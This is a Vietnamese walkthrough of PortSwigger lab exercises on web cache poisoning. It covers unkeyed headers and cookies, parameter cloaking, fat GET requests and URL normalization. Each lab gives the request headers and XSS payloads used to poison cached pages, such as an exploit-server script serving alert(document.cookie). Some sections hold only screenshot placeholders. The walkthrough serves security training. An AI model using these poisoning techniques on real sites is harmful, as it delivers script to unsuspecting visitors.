# __Web cache poisoning là gì?__
Web cache poisoning là kỹ thuật kẻ tấn công lợi dụng cơ chế lưu đệm (cache) của server để đầu độc response được cache lại bằng payload độc hại (thường qua các HTTP header không nằm trong cache key — **unkeyed header**). Khi người dùng bình thường truy cập cùng đường dẫn đó, server sẽ trả về response đã bị đầu độc từ cache.

---

# __Lab: Web cache poisoning with an unkeyed header__
Access lab, bắt request trang chủ `GET /` bằng Burp Suite rồi Send to Repeater.

Để tránh ảnh hưởng tới người dùng thật trong lúc test, thêm tham số cache buster (ví dụ `/?cd=test123`) và chèn header `X-Forwarded-Host` trỏ về domain của exploit server:

![alt text](images/image-1.png)

Send request và quan sát response trả về có `Cache-Control: max-age=30`, `Age: 0`, `X-Cache: miss` (lần đầu chưa có trong cache, gửi lại lần nữa sẽ thành `X-Cache: hit`). Đồng thời giá trị của `X-Forwarded-Host` được phản ánh vào đường dẫn load file JS (`/resources/js/tracking.js`) trong response.

![alt text](images/image-2.png)

Qua exploit server, tạo file tại đường dẫn `/resources/js/tracking.js` với `Content-Type: application/javascript; charset=utf-8`, body là `alert(document.cookie)` rồi Store lại:

![alt text](images/image-4.png)

Quay lại Repeater, xóa tham số cache buster để request về lại `GET /` kèm header `X-Forwarded-Host` trỏ tới exploit server. Gửi request liên tục (đặc biệt khi `X-Cache: miss` hoặc hết 30s cache) để đầu độc cache cho trang chủ `/`:

![alt text](images/image-3.png)

Đợi nạn nhân truy cập trang chủ nhận response đã bị cache độc hại và hoàn thành bài lab.

![alt text](images/image.png)


# __Lab: Web cache poisoning with an unkeyed cookie__
Access lab, mở trang chủ bằng Burp Browser. Vào Burp Suite → Proxy → HTTP history, bắt request `GET /` rồi Send to Repeater.

Quan sát response trả về có `Set-Cookie: fehost=prod-cache-01`. Giá trị cookie `fehost` được phản chiếu (reflect) trực tiếp bên trong một chuỗi JS có dấu ngoặc kép (`"prod-cache-01"`) trong body response.

![alt text](images/image-5.png)

Để test an toàn không ảnh hưởng cache thật, thêm cache buster (ví dụ `GET /?cb=1234`) và sửa cookie thành `fehost=testvalue123`. Send và kiểm tra `testvalue123` được phản chiếu vào response.

![alt text](images/image-6.png)

Chèn payload XSS vào cookie `fehost`:
```
Cookie: fehost=someString"-alert(1)-"someString
```

Send liên tục trong Repeater cho đến khi response header hiện `X-Cache: hit` (chứng tỏ payload đã được lưu vào cache).

![alt text](images/image-7.png)

Truy cập `https://0a97001104eb379a80a249b500a300f4.web-security-academy.net/?cb=1234` trên browser để xác nhận popup `alert(1)` chạy từ cache.

![alt text](images/image-8.png)

Quay lại Repeater, xóa tham số cache buster để request về lại `GET /` kèm cookie chứa payload XSS. Send liên tục để giữ cache luôn ở trạng thái `X-Cache: hit` cho đến khi nạn nhân truy cập trang chủ và hoàn thành bài lab.

![alt text](images/image-9.png)


# __Lab: Web cache poisoning with multiple headers__
Access lab, bắt request trang chủ `GET /` bằng Burp Suite rồi Send to Repeater.

![alt text](images/image-13.png)

Thêm cache buster (ví dụ `GET /?cb=1234`) để test an toàn. 

![alt text](images/image-10.png)

Thử thêm header `X-Forwarded-Scheme: http`, send thấy server trả về `302 Found` redirect về HTTPS (tức là server có xử lý header này).

![alt text](images/image-11.png)

Giữ nguyên `X-Forwarded-Scheme: http`, thêm tiếp header `X-Forwarded-Host: exploit-0ac900bd04a9da6c80ae2a3901f30006.exploit-server.net`. Khi này response `302` sẽ redirect về `http://exploit-0ac900bd04a9da6c80ae2a3901f30006.exploit-server.net/resources/js/tracking.js`.

Qua exploit server, tạo file tại đường dẫn `/resources/js/tracking.js` với `Content-Type: application/javascript; charset=utf-8`, body là `alert(document.cookie)` rồi Store lại.

![alt text](images/image-12.png)

Quay lại Repeater, xóa cache buster về `GET /`, giữ cả 2 header `X-Forwarded-Scheme: http` và `X-Forwarded-Host: exploit-0ac900bd04a9da6c80ae2a3901f30006.exploit-server.net`. Send liên tục cho tới khi thấy `X-Cache: hit` để đầu độc cache

![alt text](images/image-14.png)


# __Lab: Targeted web cache poisoning using an unknown header__
Access lab, bắt request `GET /` bằng Burp Suite rồi Send to Repeater. Quan sát response header có `Vary: User-Agent`, nghĩa là cache sẽ tách cache key theo từng `User-Agent` khác nhau.

![alt text](images/image-15.png)

Dùng extension **Param Miner** (chuột phải vào request → `Extensions` → `Param Miner` → `Guess headers`) để dò ra unkeyed header ẩn (ví dụ `X-Host`).

![alt text](images/image-16.png)

Test thêm cache buster `GET /?cb=1234` và header `X-Host: <exploit-server-id>.exploit-server.net`, kiểm tra response thấy giá trị `X-Host` được phản ánh vào đường dẫn load script `/resources/js/tracking.js`.

![alt text](images/image-17.png)

Qua phần comment trên web, chèn `<img src="https://exploit-0a78000303fb879180bf02a501d100b8.exploit-server.net/foo">` để nạn nhân tự động load, rồi vào **Access log** trên exploit server xem `User-Agent` của nạn nhân.

![alt text](images/image-18.png)

Trên exploit server, tạo file `/resources/js/tracking.js` với body `alert(document.cookie)` rồi Store lại.

Quay lại Repeater, xóa cache buster về `GET /`, đổi `User-Agent` thành đúng `User-Agent` của nạn nhân, kèm header `X-Host: exploit-0a78000303fb879180bf02a501d100b8.exploit-server.net`. Send liên tục cho tới khi `X-Cache: hit` để đầu độc đúng cache của nạn nhân và hoàn thành bài lab.

![alt text](images/image-19.png)

![alt text](images/image-20.png)


# __Lab: Web cache poisoning via an unkeyed query string__
Access lab, bắt request `GET /` bằng Burp Suite rồi Send to Repeater.

Nhận thấy toàn bộ query string không nằm trong cache key (thêm `/?test=123` vẫn trả về `X-Cache: hit` nếu trước đó đã cache `/`), nhưng giá trị trên URL lại được phản ánh vào response (ví dụ trong thẻ `<link rel="canonical" ...>`).

<!-- Dán ảnh test query string không nằm trong cache key vào đây -->

Vì toàn bộ query string bị bỏ qua khỏi cache key, ta dùng unkeyed header (như `Origin` hoặc `X-Forwarded-Host` nếu cần) hoặc cache buster bằng header khác (nếu có) để test, sau đó chèn payload XSS trực tiếp vào query string:
```
GET /?evil='/><script>alert(1)</script> HTTP/2
```

<!-- Dán ảnh request chứa payload XSS + response reflect vào đây -->

Đợi cache cũ hết hạn (`Age` reset về `0` / `X-Cache: miss`), send request chứa payload để cache lại rồi gửi tiếp tới khi `X-Cache: hit` nhằm hoàn thành bài lab.

<!-- Dán ảnh Lab Solved vào đây -->


# __Lab: Web cache poisoning via an unkeyed query parameter__
Access lab, bắt request `GET /` bằng Burp Suite rồi Send to Repeater.

Dùng **Param Miner** (`Guess query parameters`) hoặc thử các tham số analytics phổ biến (như `utm_content`). Nhận thấy `utm_content` bị cache loại khỏi cache key (đổi giá trị `utm_content` vẫn dính `X-Cache: hit` của `/`), nhưng lại được phản ánh vào response.

<!-- Dán ảnh kiểm tra utm_content là unkeyed parameter vào đây -->

Dùng cache buster khác (ví dụ `/?cb=1234&utm_content=test`) để test payload XSS thoát khỏi ngữ cảnh HTML/JS:
```
GET /?utm_content='/><script>alert(1)</script> HTTP/2
```

<!-- Dán ảnh Repeater với payload utm_content + X-Cache: hit vào đây -->

Xóa `cb=1234`, giữ lại `/?utm_content='/><script>alert(1)</script>` và send liên tục khi cache hết hạn cho tới khi `X-Cache: hit` để đầu độc trang chủ `/` và hoàn thành bài lab.

<!-- Dán ảnh Lab Solved vào đây -->


# __Lab: Parameter cloaking__
Access lab, bắt request trang chủ và các file JS (ví dụ `/js/geolocate.js?callback=setCountryCookie`) bằng Burp Suite rồi Send to Repeater.

Phát hiện tham số `utm_content` bị cache bỏ qua khỏi cache key, đồng thời cache và backend phân tích dấu chấm phẩy `;` khác nhau: cache xem cả cụm sau `utm_content=` (gồm cả `;callback=...`) là giá trị của `utm_content`, còn backend tách `;` thành tham số riêng.

<!-- Dán ảnh test parameter cloaking với dấu ; vào đây -->

Chèn payload lợi dụng `utm_content` kết hợp `;callback=alert(1)` vào request `/js/geolocate.js`:
```
GET /js/geolocate.js?callback=setCountryCookie&utm_content=foo;callback=alert(1) HTTP/2
```

<!-- Dán ảnh Repeater với payload parameter cloaking + X-Cache: hit vào đây -->

Send liên tục cho tới khi `X-Cache: hit` để cache response trả về `alert(1)(...)`. Khi nạn nhân truy cập trang chủ load `/js/geolocate.js?callback=setCountryCookie`, trình duyệt sẽ nhận response đã bị đầu độc và hoàn thành bài lab.

<!-- Dán ảnh Lab Solved vào đây -->


# __Lab: Web cache poisoning via a fat GET request__
Access lab, bắt request `/js/geolocate.js?callback=setCountryCookie` bằng Burp Suite rồi Send to Repeater.

Cache chỉ dùng request line (`GET /js/geolocate.js?callback=setCountryCookie`) làm cache key và bỏ qua phần request body. Tuy nhiên backend lại ưu tiên đọc tham số `callback` từ body ngay cả khi method là `GET` (fat GET request).

<!-- Dán ảnh test gửi callback trong body của GET request vào đây -->

Giữ nguyên method `GET` và đường dẫn `/js/geolocate.js?callback=setCountryCookie`, thêm header `Content-Type: application/x-www-form-urlencoded` (nếu cần) và đặt payload vào body:
```
callback=alert(1)
```

Send liên tục cho tới khi thấy `X-Cache: hit` và response body trả về `alert(1)(...)`. Nạn nhân load lại trang chủ sẽ thực thi `alert(1)` và hoàn thành bài lab.

<!-- Dán ảnh Repeater fat GET + X-Cache: hit và Lab Solved vào đây -->


# __Lab: URL normalization__
Access lab, bắt request một đường dẫn không tồn tại như `GET /abc` bằng Burp Suite rồi Send to Repeater.

Nhận thấy trang 404 phản ánh trực tiếp đường dẫn URL vào response mà không encode (ví dụ `<p>Not found: /abc</p>`). Tuy nhiên nếu mở trực tiếp trên trình duyệt, trình duyệt sẽ tự URL-encode ký tự `<` `>` thành `%3C` `%3E` nên không chạy XSS trực tiếp được.

<!-- Dán ảnh response 404 reflect path vào đây -->

Lợi dụng việc cache thực hiện **URL normalization** trước khi tạo cache key (tức là `<script>` và `%3Cscript%3E` có cùng cache key). Trong Burp Repeater, gửi payload chưa encode trực tiếp trên path:
```
GET /random</p><script>alert(1)</script><p> HTTP/2
```

<!-- Dán ảnh Repeater với payload raw trên path + X-Cache: hit vào đây -->

Send liên tục cho tới khi `X-Cache: hit`. Sau đó submit/deliver link `https://<lab-id>.web-security-academy.net/random</p><script>alert(1)</script><p>` cho nạn nhân (dù trình duyệt nạn nhân gửi `%3Cscript%3E`, cache vẫn map về bản đã poison) để hoàn thành bài lab.

<!-- Dán ảnh Lab Solved vào đây -->



